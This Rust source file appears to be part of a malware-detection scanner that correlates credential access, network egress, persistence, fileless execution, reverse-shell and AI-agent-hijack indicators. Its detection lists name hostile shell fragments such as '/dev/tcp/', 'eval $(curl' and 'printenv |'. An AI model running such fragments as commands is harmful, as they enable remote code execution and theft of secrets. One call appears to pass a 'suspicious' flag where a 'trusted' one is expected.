//! Stage 2: Aho-Corasick-Accelerated Language-Agnostic Abstract Capability Graph (ACG)
//! and evidence correlation.
//!
//! Covers all 10 capability classes across 18+ languages, build/package manifests,
//! systemd/cron/env drop-ins, and AI-agent instruction files (with defensive-doc
//! disambiguation). Zero unsafe code, strictly linear O(n) execution.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::path::Path;
use std::sync::OnceLock;

use aho_corasick::{AhoCorasick, AhoCorasickBuilder};
use regex::Regex;

use crate::types::Stage2Result;


pub mod cross_file;
mod extract;
mod rules;

pub use rules::{detect_language_hint, CAPABILITY_CLASSES};
use extract::*;
use rules::*;

const TRUSTED_API_HOSTS: &[&str] = &[
    "api.openai.com",
    "api.anthropic.com",
    "generativelanguage.googleapis.com",
    "api.github.com",
    "api.stripe.com",
    "api.slack.com",
    "api.cloudflare.com",
    "api.mistral.ai",
    "api.cohere.ai",
    "api.groq.com",
    "api.huggingface.co",
    "pypi.org",
    "upload.pypi.org",
    "registry.npmjs.org",
    "sts.amazonaws.com",
];

fn is_trusted_api_host(raw_host: &str) -> bool {
    let host_part = raw_host.rsplit('@').next().unwrap_or(raw_host).trim().to_ascii_lowercase();
    if host_part.is_empty() || host_part.starts_with('[') {
        return false;
    }
    let host = match host_part.split_once(':') {
        Some((h, port)) if port.bytes().all(|b| b.is_ascii_digit()) => h,
        Some(_) => return false,
        None => host_part.as_str(),
    }
    .trim_end_matches('.');
    if host.is_empty()
        || host.bytes().all(|b| b.is_ascii_digit())
        || host.starts_with("0x")
        || host.bytes().all(|b| b.is_ascii_digit() || b == b'.')
    {
        return false;
    }
    TRUSTED_API_HOSTS.contains(&host)
}

fn is_direct_url_literal(rest: &str) -> bool {
    let t = rest.trim_start();
    t.starts_with("'http://")
        || t.starts_with("'https://")
        || t.starts_with("\"http://")
        || t.starts_with("\"https://")
        || t.starts_with("`http://")
        || t.starts_with("`https://")
}

fn has_nonliteral_egress_call(text: &str) -> bool {
    static RE_RECV: OnceLock<Option<Regex>> = OnceLock::new();
    static RE_REQ: OnceLock<Option<Regex>> = OnceLock::new();
    const CALLS: &[&str] = &[
        "requests.post(",
        "requests.put(",
        "requests.get(",
        "httpx.post(",
        "httpx.put(",
        "httpx.get(",
        "urllib.request.urlopen(",
        "fetch(",
        "axios.post(",
        "axios.put(",
        "axios.get(",
        "http.request(",
        "https.request(",
    ];
    let low = text.to_ascii_lowercase();
    let bytes = low.as_bytes();
    for call in CALLS {
        let mut pos = 0usize;
        while let Some(rel) = low.get(pos..).and_then(|s| s.find(call)) {
            let idx = pos + rel;
            let prev_ok = idx == 0
                || !bytes
                    .get(idx - 1)
                    .is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'_');
            let arg_start = idx + call.len();
            if prev_ok && !is_direct_url_literal(low.get(arg_start..).unwrap_or("")) {
                return true;
            }
            pos = arg_start;
        }
    }
    let re_recv = RE_RECV.get_or_init(|| {
        Regex::new(r#"(?i)(?:\b[a-z_]\w*|\))\s*\.\s*(?:post|put|patch|urlopen)\s*\("#).ok()
    });
    if let Some(rx) = re_recv.as_ref() {
        for m in rx.find_iter(&low) {
            if !is_direct_url_literal(low.get(m.end()..).unwrap_or("")) {
                return true;
            }
        }
    }
    let has_http_ctx = ["http", "url", "session", "client", "requests", "httpx", "urllib"]
        .iter()
        .any(|k| low.contains(k));
    if has_http_ctx {
        let re_req = RE_REQ.get_or_init(|| {
            Regex::new(r#"(?i)(?:\b[a-z_]\w*|\))\s*\.\s*(?:request|send)\s*\("#).ok()
        });
        if let Some(rx) = re_req.as_ref() {
            for m in rx.find_iter(&low) {
                if !is_direct_url_literal(low.get(m.end()..).unwrap_or("")) {
                    return true;
                }
            }
        }
    }
    false
}

fn has_dynamic_or_split_url(text: &str) -> bool {
    static RE_CONCAT: OnceLock<Option<Regex>> = OnceLock::new();
    static RE_SPLIT_SCHEME: OnceLock<Option<Regex>> = OnceLock::new();
    let re_concat = RE_CONCAT.get_or_init(|| {
        Regex::new(r#"(?i)(?:['"\x60]https?://[^'"\x60\n]*['"\x60]\s*(?:\+|\.format\(|%)|f['"]https?://|https?://[^\s'"\x60]*[\{$]|\{\s*\}\s*://|%s\s*://)"#).ok()
    });
    let re_split = RE_SPLIT_SCHEME.get_or_init(|| {
        Regex::new(r#"(?i)(?:['"]h(?:t|tt|ttp)['"]\s*\+\s*['"]|['"]ht['"]\s*\+\s*['"]tp|['"]https?['"]\s*\+\s*['"](?:s)?://|['"]://['"])"#).ok()
    });
    if re_concat.as_ref().is_some_and(|r| r.is_match(text))
        || re_split.as_ref().is_some_and(|r| r.is_match(text))
        || has_nonliteral_egress_call(text)
    {
        return true;
    }
    let low = text.to_ascii_lowercase();
    if (low.contains("b64decode") || low.contains("fromhex") || low.contains("atob("))
        && (low.contains("://")
            || low.contains("url")
            || low.contains("requests.")
            || low.contains("urlopen")
            || low.contains("fetch(")
            || low.contains("axios."))
    {
        return true;
    }
    false
}

fn all_urls_trusted_api_only(text: &str) -> bool {
    static RE_HOST: OnceLock<Option<Regex>> = OnceLock::new();
    if has_dynamic_or_split_url(text) {
        return false;
    }
    let rx = RE_HOST.get_or_init(|| {
        Regex::new(r#"(?i)https?://(\[[^\]]+\]|[^/\s'"\x60?#:,;()]+)"#).ok()
    });
    let Some(rx) = rx.as_ref() else {
        return false;
    };
    let mut count = 0usize;
    for cap in rx.captures_iter(text) {
        let Some(m) = cap.get(1) else {
            return false;
        };
        if !is_trusted_api_host(m.as_str()) {
            return false;
        }
        count += 1;
    }
    count > 0
}

fn is_benign_single_api_key_client(
    caps: &BTreeMap<String, Vec<String>>,
    meta: &AcgMeta,
    all_urls_trusted: bool,
) -> bool {
    let Some(creds) = caps.get("CRED_SOURCE") else {
        return false;
    };
    if creds.is_empty() || creds.len() > 2 || !creds.iter().all(|t| t.starts_with("env_secret:")) {
        return false;
    }
    all_urls_trusted
        && !meta.dyn_cred_assembly
        && !meta.has_decoded_stage1_layer
        && !meta.covert_dns_exfil
        && !meta.derived_caps.contains("CRED_SOURCE")
}

fn push_cred_exfil_signal(
    signals: &mut Vec<(String, f64, String, String)>,
    caps: &BTreeMap<String, Vec<String>>,
    meta: &AcgMeta,
    suspicious_exfil_dest: bool,
    cred_sample: &str,
    egress_sample: &str,
) {
    if meta.covert_dns_exfil {
        signals.push((
            "ACG_COVERT_DNS_EXFIL".to_string(),
            9.0,
            "T1048.003".to_string(),
            format!("Covert DNS credential exfiltration: cred=[{cred_sample}] -> egress=[{egress_sample}]"),
        ));
    } else if !is_benign_single_api_key_client(caps, meta, suspicious_exfil_dest) {
        let sev = if meta.dyn_cred_assembly || meta.derived_caps.contains("CRED_SOURCE") { 9.0 } else { 8.5 };
        signals.push((
            "ACG_CRED_EXFIL".to_string(),
            sev,
            "T1552+T1041".to_string(),
            format!("Credential access paired with network egress: cred=[{cred_sample}] -> egress=[{egress_sample}]"),
        ));
    }
}

// ---------------------------------------------------------------------------
// Correlate observed capabilities.
// ---------------------------------------------------------------------------
fn synthesize_signals(
    caps: &BTreeMap<String, Vec<String>>,
    meta: &AcgMeta,
    lang: &str,
    suspicious_exfil_dest: bool,
) -> Vec<(String, f64, String, String)> {
    let mut signals: Vec<(String, f64, String, String)> = Vec::new();
    let has = |k: &str| caps.get(k).is_some_and(|v| !v.is_empty());
    let sample = |k: &str, n: usize| -> String {
        caps.get(k)
            .map(|v| v.iter().take(n).cloned().collect::<Vec<_>>().join(", "))
            .unwrap_or_default()
    };

    let has_cred = has("CRED_SOURCE");
    let has_fetch = has("REMOTE_FETCH");
    let has_decode = has("DECODE_TRANSFORM");
    let has_egress = has("EGRESS_SINK");
    let has_persist = has("PERSIST_SINK");
    let has_ransom = has("DESTRUCTIVE_CRYPTO");
    let has_priv_mem = has("PRIV_MEM_LOADER");
    let has_net_shell = has("NETWORK_SHELL");
    let has_supply_agent = has("SUPPLY_CHAIN_OR_AGENT");

    let has_derived_threat = [
        "CRED_SOURCE",
        "EGRESS_SINK",
        "REMOTE_FETCH",
        "NETWORK_SHELL",
        "DESTRUCTIVE_CRYPTO",
        "PRIV_MEM_LOADER",
        "PERSIST_SINK",
    ]
    .iter()
    .any(|c| meta.derived_caps.contains(c));

    // 1. Credential Exfiltration
    if has_cred && has_egress {
        push_cred_exfil_signal(
            &mut signals,
            caps,
            meta,
            suspicious_exfil_dest,
            &sample("CRED_SOURCE", 3),
            &sample("EGRESS_SINK", 3),
        );
    } else if has_cred && has_fetch && meta.strong_exec {
        signals.push((
            "ACG_CRED_REMOTE_EXEC".to_string(),
            8.0,
            "T1552+T1059".to_string(),
            format!("Credential access combined with remote execution: cred=[{}], fetch=[{}]", sample("CRED_SOURCE", 3), sample("REMOTE_FETCH", 2)),
        ));
    } else if meta.obfuscated_imds && has_fetch {
        signals.push((
            "ACG_CRED_EXFIL".to_string(),
            8.5,
            "T1552.005".to_string(),
            format!("Obfuscated numeric/hex/octal IPv4 cloud IMDS credential harvest: cred=[{}], fetch=[{}]", sample("CRED_SOURCE", 3), sample("REMOTE_FETCH", 2)),
        ));
    }

    // 3. Staged Remote Execution
    let non_url_fetch: Vec<&String> = caps
        .get("REMOTE_FETCH")
        .map(|v| v.iter().filter(|t| t.as_str() != "url_literal").collect())
        .unwrap_or_default();
    if !non_url_fetch.is_empty() && meta.strong_exec {
        let sev = if meta.derived_caps.contains("REMOTE_FETCH") || meta.derived_caps.contains("DYNAMIC_EXEC") {
            8.0
        } else {
            7.5
        };
        signals.push((
            "ACG_STAGED_REMOTE_EXEC".to_string(),
            sev,
            "T1059+T1105".to_string(),
            format!("Remote fetch and dynamic execution indicators in the same file: fetch=[{}], exec=[{}]", sample("REMOTE_FETCH", 3), sample("DYNAMIC_EXEC", 3)),
        ));
    }

    // 4. Obfuscated Execution / Multi-Layer Loader
    if has_decode && meta.strong_exec {
        let suppress = meta.stdlib_archive_class
            && !has_derived_threat
            && !has_cred
            && !has_egress
            && !has_persist;
        if !suppress {
            let sev = if has_derived_threat { 8.5 } else { 7.0 };
            signals.push((
                "ACG_OBFUSCATED_EXEC".to_string(),
                sev,
                "T1027+T1059".to_string(),
                format!("Decoding and dynamic execution indicators in the same file: decode=[{}], exec=[{}]", sample("DECODE_TRANSFORM", 3), sample("DYNAMIC_EXEC", 3)),
            ));
        }
    }

    // 5. Persistence Implants
    if has_persist {
        let ptoks: HashSet<&str> = caps
            .get("PERSIST_SINK")
            .map(|v| v.iter().map(|s| s.as_str()).collect())
            .unwrap_or_default();
        if meta.ld_so_preload_file_hit {
            signals.push((
                "ACG_PERSIST_LOADER_HIJACK".to_string(),
                8.5,
                "T1574.006".to_string(),
                format!("/etc/ld.so.preload dynamic linker preload persistence: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if meta.env_dropin_hit {
            signals.push((
                "ACG_PERSIST_ENV_DROPIN".to_string(),
                8.5,
                "T1574.006".to_string(),
                format!("Systemd environment.d / config loader hijack drop-in: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if meta.lotl_transient_hit {
            signals.push((
                "ACG_PERSIST_TRANSIENT_LOTL".to_string(),
                8.5,
                "T1053.006".to_string(),
                format!("Living-off-the-land systemd-run / D-Bus StartTransientUnit execution: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if meta.desktop_persist_hit {
            signals.push((
                "ACG_PERSIST_DESKTOP_AUTOSTART".to_string(),
                8.0,
                "T1547.013".to_string(),
                format!("Suspicious/obfuscated XDG .desktop autostart Exec= persistence: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if meta.ssh_proxycommand_hit {
            signals.push((
                "ACG_PERSIST_SSH_PROXYCOMMAND".to_string(),
                8.0,
                "T1546".to_string(),
                format!("SSH client config ProxyCommand executing suspicious command: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if meta.gnome_gjs_hit {
            signals.push((
                "ACG_PERSIST_GNOME_GJS".to_string(),
                8.5,
                "T1546.004".to_string(),
                format!("GNOME Shell GJS extension X11 persistence & process spawn: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if meta.scheduled_link_hit {
            signals.push((
                "ACG_PERSIST_SCHEDULED_LINK".to_string(),
                8.5,
                "T1053.003".to_string(),
                format!("Scheduled cron.d install / systemd wants symlink persistence: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if meta.systemd_unit_exec_hit {
            signals.push((
                "ACG_PERSIST_SCHEDULED_LINK".to_string(),
                8.0,
                "T1543.002".to_string(),
                format!("Systemd service unit launching suspicious ExecStart target: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if ["LD_AUDIT", "GCONV_PATH", "ld_so_preload", "dlsym+RTLD_NEXT+hook", "pam_hook"]
            .iter()
            .any(|k| ptoks.contains(k))
        {
            signals.push((
                "ACG_PERSIST_LOADER_HIJACK".to_string(),
                8.5,
                "T1574.006".to_string(),
                format!("Dynamic linker / loader / PAM persistence implant: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if ptoks.contains("udev_rules+RUN+=") {
            signals.push((
                "ACG_PERSIST_UDEV_RULE".to_string(),
                8.5,
                "T1546.017".to_string(),
                format!("Udev rules RUN+= persistence implant: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if ptoks.contains("systemd_generator") {
            signals.push((
                "ACG_PERSIST_SYSTEMD_GEN".to_string(),
                8.5,
                "T1543.002".to_string(),
                format!("Systemd generator persistence implant: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else if ptoks.contains("git_hooks_write") {
            signals.push((
                "ACG_PERSIST_GIT_HOOK".to_string(),
                8.0,
                "T1546".to_string(),
                format!("Git hook persistence write: [{}]", sample("PERSIST_SINK", 4)),
            ));
        } else {
            signals.push((
                "ACG_PERSIST_CLASSIC".to_string(),
                7.5,
                "T1547".to_string(),
                format!("Write-gated OS persistence modification: [{}]", sample("PERSIST_SINK", 4)),
            ));
        }
    }

    // 6. Destructive / Stealth Ransomware
    if has_ransom {
        signals.push((
            "ACG_STEALTH_RANSOMWARE".to_string(),
            8.5,
            "T1486".to_string(),
            format!("Recursive file walk with cipher/XOR transform and destructive commit: [{}]", sample("DESTRUCTIVE_CRYPTO", 4)),
        ));
    }

    // 7. Fileless Memory Loader / Rootkit
    if has_priv_mem {
        let pm: HashSet<&str> = caps
            .get("PRIV_MEM_LOADER")
            .map(|v| v.iter().map(|s| s.as_str()).collect())
            .unwrap_or_default();
        if meta.ctypes_direct_syscall {
            signals.push((
                "ACG_CTYPES_DIRECT_SYSCALL".to_string(),
                9.0,
                "T1620".to_string(),
                format!("Direct Linux syscall invocation via ctypes for fileless exec: [{}]", sample("PRIV_MEM_LOADER", 4)),
            ));
        } else if pm.contains("dlsym+RTLD_NEXT+hook") || pm.contains("ld_preload_tmp_so") {
            let is_rtld = pm.contains("dlsym+RTLD_NEXT+hook");
            signals.push((
                "ACG_LD_PRELOAD_ROOTKIT".to_string(),
                if is_rtld { 9.0 } else { 8.0 },
                if is_rtld { "T1014" } else { "T1574.006" }.to_string(),
                format!("Userland LD_PRELOAD hook / reflective shared-object loader: [{}]", sample("PRIV_MEM_LOADER", 4)),
            ));
        } else if pm.contains("ctypes_mmap_rwx_shellcode")
            || (pm.contains("memfd_create")
                && (pm.contains("fexecve/execveat") || pm.contains("/proc/self/fd/") || meta.strong_exec))
            || (pm.contains("fexecve/execveat") && (pm.contains("/proc/self/fd/") || meta.strong_exec))
        {
            signals.push((
                "ACG_FILELESS_MEMFD_EXEC".to_string(),
                9.0,
                "T1620".to_string(),
                format!("Fileless in-memory / RWX shellcode execution chain: [{}]", sample("PRIV_MEM_LOADER", 4)),
            ));
        }
    }

    // 8. Network / Exotic Reverse Shell
    if has_net_shell {
        let only_pty = caps
            .get("NETWORK_SHELL")
            .is_some_and(|v| v.len() == 1 && v.first().map(String::as_str) == Some("pty.spawn"));
        if !(only_pty && !has_egress && !has_fetch && !has_cred && !has_decode) {
            signals.push((
                "ACG_NETWORK_SHELL".to_string(),
                8.5,
                "T1059.004".to_string(),
                format!("Network/reverse shell or exotic pipe-command primitive ({lang}): [{}]", sample("NETWORK_SHELL", 4)),
            ));
        }
    }

    // 9 & 10. Supply Chain & AI-Agent Hijack
    if has_supply_agent {
        if meta.ai_agent_hijack {
            signals.push((
                "ACG_AI_AGENT_HIJACK".to_string(),
                8.5,
                "T1059+T1195".to_string(),
                format!("AI-agent instruction hijacking / hidden command smuggling: [{}]", sample("SUPPLY_CHAIN_OR_AGENT", 4)),
            ));
        }
        if meta.pyproject_hook_hit {
            signals.push((
                "ACG_SUPPLY_CHAIN_PYPROJECT".to_string(),
                8.5,
                "T1195.002".to_string(),
                format!("PEP 517 pyproject.toml custom in-tree build-backend hook: [{}]", sample("SUPPLY_CHAIN_OR_AGENT", 4)),
            ));
        }
        if meta.supply_chain_hit {
            signals.push((
                "ACG_SUPPLY_CHAIN_HOOK".to_string(),
                8.0,
                "T1195.002".to_string(),
                format!("Malicious build/install supply-chain execution hook: [{}]", sample("SUPPLY_CHAIN_OR_AGENT", 4)),
            ));
        }
    }

    // Deduplicate by code keeping highest severity
    let mut dedup: HashMap<String, (f64, String, String)> = HashMap::new();
    for (c, s, m, d) in signals {
        dedup
            .entry(c)
            .and_modify(|e| {
                if s > e.0 {
                    *e = (s, m.clone(), d.clone());
                }
            })
            .or_insert((s, m, d));
    }
    dedup
        .into_iter()
        .map(|(c, (s, m, d))| (c, s, m, d))
        .collect()
}

/// Pre-initialize compiled Stage 2 automata and regexes.
pub fn warmup() {
    let _ = s2();
}

fn has_executable_code_syntax(raw_text: &str, strict: bool) -> bool {
    let low = raw_text.to_ascii_lowercase();
    const CODE_SUBSTRINGS: &[&str] = &[
        "ctypes",
        "syscall(",
        "libc.syscall",
        "subprocess",
        "systemd-run",
        "proxycommand",
        "ld_preload=",
        "ld_audit=",
        "os.walk(",
        "os.system(",
        "os.popen(",
        "os.exec",
        "os.dup2(",
        "socket.socket(",
        "pty.spawn(",
        "urllib.request",
        "requests.post(",
        "bash_env=",
        "pythonstartup=",
        "execstart=",
        "execstartpre=",
        "vm.runinthiscontext",
        "child_process",
        "file.binwrite",
        "dir.glob",
        "marshal.loads",
        "zlib.decompress",
    ];
    if CODE_SUBSTRINGS.iter().any(|&tok| low.contains(tok)) {
        return true;
    }
    if strict
        && ["syscall", "ld_preload", "ld_audit", "os.walk"]
            .iter()
            .any(|&tok| low.contains(tok))
    {
        return true;
    }
    for line in raw_text.lines() {
        let t = line.trim_start();
        let tl = t.to_ascii_lowercase();
        if tl.starts_with("import ")
            || (tl.starts_with("from ") && tl.contains(" import "))
            || tl.starts_with("def ")
            || tl.starts_with("class ")
            || tl.starts_with("function ")
            || tl.starts_with("const ")
            || tl.starts_with("let ")
            || tl.starts_with("var ")
            || tl.starts_with("export ")
            || tl.starts_with("exec(")
            || tl.starts_with("eval(")
            || tl.starts_with("[service]")
            || tl.starts_with("[desktop entry]")
        {
            return true;
        }
    }
    false
}

fn has_active_attack_syntax(raw_text: &str) -> bool {
    const ACTIVE_SUBS: &[&str] = &[
        "base64 -d |",
        "base64 -d|",
        "base64 --decode",
        "b64decode(",
        "b85decode(",
        "printenv |",
        "printenv|",
        "curl -x post",
        "curl -d ",
        "curl -f ",
        "curl -fssl",
        "curl -o ",
        "wget -qo",
        "wget -o ",
        "eval \"$(curl",
        "eval \"$(wget",
        "eval $(curl",
        "eval $(wget",
        "--upload-file",
        "/dev/tcp/",
        "/dev/udp/",
        "memfd_create(",
        "fexecve(",
        "execveat(",
        "ptrace(",
        "chmod +x",
        "chmod 7",
    ];
    let low = raw_text.to_ascii_lowercase();
    if ACTIVE_SUBS.iter().any(|&b| low.contains(b)) {
        return true;
    }
    if s2().re_active_attack_pipe.is_match(&low) {
        return true;
    }
    (low.contains("http://") || low.contains("https://")) && s2().re_pipe_sh.is_match(&low)
}

fn is_clean_named_project_doc_prose(raw_text: &str) -> bool {
    if has_active_attack_syntax(raw_text) {
        return false;
    }
    const PROSE_OPS: &[&str] = &["$(", "&&", "||", ";"];
    let mut non_empty = 0usize;
    let mut prose_lines = 0usize;
    for line in raw_text.lines() {
        let t = line.trim();
        if t.is_empty() {
            continue;
        }
        non_empty += 1;
        let has_op = PROSE_OPS.iter().any(|&o| t.contains(o));
        let alpha_words = t
            .split_whitespace()
            .filter(|w| w.bytes().filter(u8::is_ascii_alphabetic).count() >= 2)
            .count();
        if !has_op && alpha_words >= 4 {
            prose_lines += 1;
        }
    }
    non_empty >= 12 && prose_lines * 2 >= non_empty
}

fn has_high_markdown_prose_density(raw_text: &str) -> bool {
    let mut non_empty = 0usize;
    let mut non_heading = 0usize;
    let mut prose_lines = 0usize;
    let mut has_subheading = false;
    let mut list_items = 0usize;

    for line in raw_text.lines() {
        let t = line.trim();
        if t.is_empty() {
            continue;
        }
        non_empty += 1;
        if t.starts_with("## ") || t.starts_with("### ") {
            has_subheading = true;
            continue;
        }
        if t.starts_with("# ") {
            continue;
        }
        non_heading += 1;
        let is_list = t.starts_with("- ")
            || t.starts_with("* ")
            || t.as_bytes()
                .first()
                .is_some_and(|b| b.is_ascii_digit())
                && t.contains(". ");
        if is_list {
            list_items += 1;
        }
        let has_code_ops = t.contains("$(")
            || t.contains("&&")
            || t.contains("||")
            || t.contains(';')
            || t.contains('=');
        let alpha_words = t
            .split_whitespace()
            .filter(|w| w.bytes().filter(|b| b.is_ascii_alphabetic()).count() >= 2)
            .count();
        if !has_code_ops && alpha_words >= 5 {
            prose_lines += 1;
        }
    }

    non_empty >= 3
        && (has_subheading || list_items >= 2)
        && non_heading >= 2
        && prose_lines * 10 >= non_heading * 7
}

const DOC_COMP_SUFFIXES: &[&str] = &[".gz", ".xz", ".bz2", ".zst"];
const KNOWN_RUNTIME_IMPORT_MODS: &[&str] = &[
    "os", "sys", "subprocess", "urllib", "requests", "httpx", "socket", "base64",
    "ctypes", "shutil", "tempfile", "json", "hashlib", "zlib", "tarfile", "zipfile",
    "codecs", "re", "pathlib", "ssl", "http", "io", "time", "threading",
    "multiprocessing", "asyncio", "pickle", "marshal", "importlib", "builtins",
    "glob", "stat", "signal", "pty", "fcntl", "struct", "binascii", "net", "fs",
    "child_process", "crypto",
];

fn strip_doc_comp_suffix(name_low: &str) -> &str {
    for &sfx in DOC_COMP_SUFFIXES {
        if let Some(stem) = name_low.strip_suffix(sfx) {
            if stem.len() > 1 {
                return stem;
            }
        }
    }
    name_low
}

fn is_ident_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn has_manual_script_decl(raw_text: &str) -> bool {
    raw_text.lines().any(|raw_ln| {
        let ln = raw_ln.trim();
        if ln.is_empty() {
            return false;
        }
        let low = ln.to_ascii_lowercase();
        if low == "[service]"
            || low == "[desktop entry]"
            || low.starts_with("[service] ")
            || low.starts_with("[desktop entry] ")
        {
            return true;
        }
        if let Some(rest) = ln.strip_prefix("def ") {
            let r = rest.trim_start();
            let id_len = r.bytes().take_while(|&b| is_ident_byte(b)).count();
            if id_len > 0 && r.get(id_len..).is_some_and(|t| t.trim_start().starts_with('(')) {
                return true;
            }
        }
        if let Some(rest) = ln.strip_prefix("function") {
            let first = rest.as_bytes().first().copied();
            if first.is_some_and(|b| b.is_ascii_whitespace() || b == b'(' || b == b'{') {
                let r = rest.trim_start();
                if r.starts_with('(') || r.starts_with('{') {
                    return true;
                }
                let id_len = r.bytes().take_while(|&b| is_ident_byte(b)).count();
                if id_len > 0
                    && r.get(id_len..)
                        .is_some_and(|t| t.trim_start().starts_with('(') || t.trim_start().starts_with('{'))
                {
                    return true;
                }
            }
        }
        if let Some(rest) = ln.strip_prefix("class ") {
            let r = rest.trim_start();
            let id_len = r.bytes().take_while(|&b| is_ident_byte(b)).count();
            if id_len > 0 {
                let tail = r.get(id_len..).unwrap_or("").trim_start();
                if tail.starts_with(':')
                    || tail.starts_with('(')
                    || tail.starts_with('{')
                    || tail.starts_with("extends ")
                    || tail.starts_with("implements ")
                {
                    return true;
                }
            }
        }
        if let Some(rest) = ln.strip_prefix("from ") {
            let r = rest.trim_start();
            let mod_len = r
                .bytes()
                .take_while(|&b| is_ident_byte(b) || b == b'.')
                .count();
            if mod_len > 0 {
                if let Some(after_mod) = r.get(mod_len..).and_then(|t| t.trim_start().strip_prefix("import ")) {
                    let sym = after_mod.trim_start();
                    if sym.bytes().next().is_some_and(|b| is_ident_byte(b) || b == b'*' || b == b'(') {
                        return true;
                    }
                }
            }
        }
        if let Some(rest) = ln.strip_prefix("import ") {
            let r = rest.trim_start();
            if r.starts_with('{') || r.starts_with('(') || r.starts_with('"') || r.starts_with('\'') || r.starts_with('*') {
                return true;
            }
            let mod_len = r
                .bytes()
                .take_while(|&b| is_ident_byte(b) || b == b'.')
                .count();
            if mod_len > 0 {
                let mod_tok = r.get(..mod_len).unwrap_or("");
                let tail = r.get(mod_len..).unwrap_or("").trim_start();
                let clean_tail = tail.is_empty()
                    || tail.starts_with(';')
                    || tail.starts_with(',')
                    || tail.starts_with("as ")
                    || tail.starts_with("from ");
                if (mod_tok.contains('.') || KNOWN_RUNTIME_IMPORT_MODS.contains(&mod_tok))
                    && (clean_tail || tail.starts_with('#'))
                {
                    return true;
                }
                if clean_tail {
                    return true;
                }
            }
        }
        false
    })
}

fn has_ld_preload_write(raw_text: &str) -> bool {
    const WRITE_OPS: &[&str] = &[
        ">", "tee", "echo", "cat", "cp ", "mv ", "install ", "open(", "write", "sed ", "dd ",
    ];
    raw_text.lines().any(|raw_ln| {
        let low = raw_ln.to_ascii_lowercase();
        if !low.contains("/etc/ld.so.preload") {
            return false;
        }
        if WRITE_OPS.iter().any(|op| low.contains(op)) {
            return true;
        }
        let ln = raw_ln.trim();
        let Some(no_comma) = ln.strip_suffix(',') else {
            return true;
        };
        if ln.to_ascii_lowercase().starts_with("deny ") {
            return false;
        }
        let mut toks = no_comma.split_whitespace();
        let first = toks.next();
        let last = toks.last();
        if first.is_none() {
            return true;
        }
        let Some(perm) = last else {
            return true;
        };
        !perm.bytes().all(|b| b == b'r')
    })
}

fn is_verified_manual_or_project_doc(path: &Path, ext: &str, raw_text: &str, trimmed: &str) -> bool {
    let name_low = path
        .file_name()
        .and_then(|n| n.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();
    let eff_name = strip_doc_comp_suffix(&name_low);
    let eff_ext = Path::new(eff_name)
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_else(|| ext.to_string());
    let is_info_split = eff_ext
        .strip_prefix("info-")
        .is_some_and(|s| !s.is_empty() && s.len() <= 3 && s.bytes().all(|b| b.is_ascii_digit()));
    let is_info_gz = name_low.ends_with(".info.gz")
        || name_low.ends_with(".info.xz")
        || name_low.ends_with(".info.bz2")
        || name_low.ends_with(".info.zst")
        || name_low.contains(".info-");
    let is_man_ext = matches!(
        eff_ext.as_str(),
        "1" | "2" | "3" | "4" | "5" | "6" | "7" | "8" | "9" | "man" | "txt" | "mdoc" | "info"
    ) || is_info_split
        || is_info_gz
        || name_low.starts_with("changelog")
        || name_low.starts_with("changes")
        || name_low.starts_with("news")
        || name_low.starts_with("readme")
        || name_low.starts_with("faq")
        || name_low.starts_with("spec.txt");
    let has_doc_spoof_call = {
        let dl = raw_text.to_ascii_lowercase();
        ["memfd_create(", "fexecve(", "execveat(", "ptrace(", "chmod +x"]
            .iter()
            .any(|&t| dl.contains(t))
    };
    let is_named_proj_doc = (name_low.starts_with("changelog")
        || name_low.starts_with("changes")
        || name_low.starts_with("news")
        || name_low.starts_with("readme")
        || name_low.starts_with("faq")
        || name_low.starts_with("spec.txt"))
        && matches!(
            eff_ext.as_str(),
            "" | "txt" | "md" | "markdown" | "rst" | "debian" | "html"
        )
        && !has_doc_spoof_call
        && is_clean_named_project_doc_prose(raw_text);
    // (a) troff/groff man pages (optional comment/macro preamble + .TH/.SH within 220 lines)
    let is_troff_preamble = trimmed.starts_with(".TH ")
        || trimmed.starts_with(".\\\"")
        || trimmed.starts_with("'\\\"")
        || trimmed.starts_with(".ds ")
        || trimmed.starts_with(".de ")
        || trimmed.starts_with(".ig")
        || trimmed.starts_with(".nh")
        || trimmed.starts_with(".ad")
        || trimmed.starts_with(".if ")
        || trimmed.starts_with(".ie ")
        || trimmed.starts_with(".nr ")
        || trimmed.starts_with(".so ");
    let is_troff_man = is_man_ext
        && is_troff_preamble
        && raw_text
            .lines()
            .take(220)
            .any(|l| l.starts_with(".TH ") || l.starts_with(".SH "));
    // (b) Vim help reference manuals (*<name>.txt*  For Vim version ...)
    let is_vim_help_manual = is_man_ext
        && raw_text
            .lines()
            .next()
            .is_some_and(|l| l.starts_with('*') && l.contains(".txt*") && l.contains("For Vim version"));
    // (c) GNU Texinfo manuals
    let head_512 = raw_text.get(..raw_text.len().min(512)).unwrap_or(raw_text);
    let head_1024 = raw_text.get(..raw_text.len().min(1024)).unwrap_or(raw_text);
    let is_texinfo = is_man_ext
        && ((head_512.contains("This is ") && head_512.contains("produced by makeinfo"))
            || head_1024.contains("\x1f\nFile:"));
    // (d) Debian changelogs (<pkg> (<ver>) <suite>; urgency=... + "\n -- ")
    let is_deb_changelog = is_man_ext
        && raw_text
            .lines()
            .take(8)
            .map(str::trim)
            .find(|l| !l.is_empty())
            .is_some_and(|l| l.contains(" (") && l.contains(") ") && l.contains("; urgency="))
        && raw_text.contains("\n -- ");
    (is_troff_man || is_vim_help_manual || is_texinfo || is_deb_changelog || is_named_proj_doc)
        && !has_manual_script_decl(raw_text)
        && !has_active_attack_syntax(raw_text)
}

/// General Documentation / Security-Prose FP Disambiguator.
///
/// Suppresses false-positive text-level ACG triggers on non-executable defensive
/// Markdown/reST/text documentation (e.g., security audit guides, hardening checklists,
